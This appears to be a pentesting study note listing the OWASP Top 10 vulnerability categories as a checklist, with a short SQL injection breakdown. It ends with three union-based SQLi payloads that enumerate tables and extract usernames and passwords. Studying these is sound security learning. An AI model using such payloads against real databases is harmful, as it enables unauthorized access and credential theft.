[← Dashboard](../../dashboard/index.md) | [📂 Phase Folder](../) | [📘 Style Guide](../../templates/DOCS-STYLE-GUIDE.md)

# 🕷️ OWASP Top 10 Vulnerabilities Deep Dive

> **Phase:** [Phase C — Web Pentesting](../) | **Tags:** `#owasp` `#sqli` `#xss` `#ssrf` `#idor` `#rce`  
> **Target:** eJPT / PortSwigger Web Security Academy Master | **Status:** ⏳ Upcoming

---

## 📑 OWASP Core Categories
- [ ] **A01: Broken Access Control (IDOR, Path Traversal, Privilege Escalation)**
- [ ] **A02: Cryptographic Failures (Weak ciphers, cleartext storage)**
- [ ] **A03: Injection (SQLi, Command Injection, LDAP, XPath)**
- [ ] **A04: Insecure Design (Missing rate limits, logic flaws)**
- [ ] **A05: Security Misconfiguration (Default credentials, debug mode on)**
- [ ] **A06: Vulnerable & Outdated Components (Known CVEs)**
- [ ] **A07: Identification & Authentication Failures (Brute-force, weak MFA, session fixation)**
- [ ] **A08: Software & Data Integrity Failures (Deserialization)**
- [ ] **A09: Security Logging & Monitoring Failures**
- [ ] **A10: Server-Side Request Forgery (SSRF)**

---

## 📝 High-Impact Attack Breakdown: SQL Injection (SQLi)
- **Types:** In-band (Error-based, Union-based), Inferential (Blind Boolean, Blind Time-based), Out-of-band
- **Union-based Payload Syntax:**
  ```sql
  ' UNION SELECT 1, table_name FROM information_schema.tables-- -
  ' UNION SELECT 1, column_name FROM information_schema.columns WHERE table_name='users'-- -
  ' UNION SELECT username, password FROM users-- -
  ```
